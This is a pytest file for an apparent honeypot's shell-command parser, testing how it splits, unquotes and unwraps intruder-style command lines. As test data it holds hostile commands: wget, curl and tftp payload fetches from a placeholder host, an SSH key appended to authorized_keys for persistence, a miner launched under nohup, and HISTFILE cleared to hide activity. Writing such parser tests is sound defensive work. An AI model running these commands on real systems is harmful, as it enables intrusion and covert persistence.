import time

import pytest

from honeylab.shell import commands_in, split_commands


def argvs(line: str) -> list[tuple[str, ...]]:
    return [c.argv for c in split_commands(line)]


@pytest.mark.parametrize(
    ("line", "expected"),
    [
        ("uname -a", [("uname", "-a")]),
        ("cd /tmp; wget http://x/a", [("cd", "/tmp"), ("wget", "http://x/a")]),
        ("a && b || c", [("a",), ("b",), ("c",)]),
        (
            "cat /proc/cpuinfo | grep name | wc -l",
            [("cat", "/proc/cpuinfo"), ("grep", "name"), ("wc", "-l")],
        ),
        ("nohup ./a &", [("nohup", "./a")]),
        ("a\nb", [("a",), ("b",)]),
        ("echo $(uname -m)", [("echo",), ("uname", "-m")]),
        ("echo `whoami`", [("echo",), ("whoami",)]),
        ("(cd /tmp && ls)", [("cd", "/tmp"), ("ls",)]),
        ("", []),
        (" ;; ;", []),
    ],
)
def test_split(line, expected):
    assert argvs(line) == expected


@pytest.mark.parametrize(
    ("line", "expected"),
    [
        ("echo 'a; b'", [("echo", "a; b")]),
        ('echo "a | b"', [("echo", "a | b")]),
        ('echo "say \\"hi\\""', [("echo", 'say "hi"')]),
        ("echo 'it'\\''s'", [("echo", "it's")]),
        ('echo ""', [("echo", "")]),
        ("echo a\\ b", [("echo", "a b")]),
        ("echo a\\\nb", [("echo", "ab")]),
        ("echo 'unclosed; rm x", [("echo", "unclosed; rm x")]),
    ],
)
def test_quotes_and_escapes(line, expected):
    assert argvs(line) == expected


def test_redirects():
    (cmd,) = split_commands('echo "ssh-rsa AAAA" >> ~/.ssh/authorized_keys')
    assert cmd.argv == ("echo", "ssh-rsa AAAA")
    assert cmd.redirects == ((">>", "~/.ssh/authorized_keys"),)


@pytest.mark.parametrize(
    ("line", "redirects"),
    [
        ("a >/dev/null 2>&1", ((">", "/dev/null"),)),
        ("a 2>/dev/null", ((">", "/dev/null"),)),
        ("a &>/dev/null", ((">", "/dev/null"),)),
        ("a>out", ((">", "out"),)),
        ("a < in", (("<", "in"),)),
        ("a >&-", ()),
    ],
)
def test_redirect_shapes(line, redirects):
    (cmd,) = split_commands(line)
    assert cmd.argv == ("a",) and cmd.redirects == redirects


def test_name_drops_the_path():
    (cmd,) = split_commands("/usr/bin/wget -q http://x/a")
    assert cmd.name == "wget" and cmd.args == ("-q", "http://x/a")


def test_text_rebuilds_a_readable_command():
    (cmd,) = split_commands("echo  'x'   >>  f")
    assert cmd.text() == "echo x >>f"


def test_hostile_line_costs_linear_time():
    line = ("'" + "a" * 10_000 + "' ; ") * 50 + "$(" * 10_000 + '"' * 10_001
    started = time.perf_counter()
    split_commands(line)
    assert time.perf_counter() - started < 1.0


# --- wrappers ----------------------------------------------------------------------------


def unwrapped(line: str) -> list[tuple[str, ...]]:
    return [c.argv for c in commands_in(line)]


@pytest.mark.parametrize(
    ("line", "expected"),
    [
        ("busybox wget http://x/a", [("wget", "http://x/a")]),
        ("/bin/busybox tftp -g x", [("tftp", "-g", "x")]),
        ("sudo -u root crontab -l", [("crontab", "-l")]),
        ("nohup nice -n 19 ./miner &", [("./miner",)]),
        ("env HISTFILE=/dev/null bash", [("bash",)]),
        ("timeout 30 curl -O http://x/a", [("curl", "-O", "http://x/a")]),
        ("busybox", [("busybox",)]),
        ("sudo", [("sudo",)]),
    ],
)
def test_wrappers_are_removed(line, expected):
    assert unwrapped(line) == expected


def test_sh_c_script_is_split_and_the_shell_kept():
    assert unwrapped('sh -c "cd /tmp; wget http://x/a"') == [
        ("sh", "-c", "cd /tmp; wget http://x/a"),
        ("cd", "/tmp"),
        ("wget", "http://x/a"),
    ]


def test_nested_shells_stop_at_max_depth():
    line = 'sh -c \'sh -c "sh -c \\"sh -c uname\\""\''
    names = [c.name for c in commands_in(line)]
    assert names.count("sh") == 4 and "uname" not in names


def test_redirects_survive_unwrapping():
    (cmd,) = commands_in("busybox echo key >> .ssh/authorized_keys")
    assert cmd.name == "echo" and cmd.redirects == ((">>", ".ssh/authorized_keys"),)


@pytest.mark.parametrize("line", ['bash -lc "wget http://x/a"', "sh -xc 'wget http://x/a'"])
def test_combined_shell_flags_still_find_the_script(line):
    assert "wget" in [c.name for c in commands_in(line)]


def test_shell_running_a_file_is_not_a_script():
    assert [c.name for c in commands_in("sh ./install.sh")] == ["sh"]
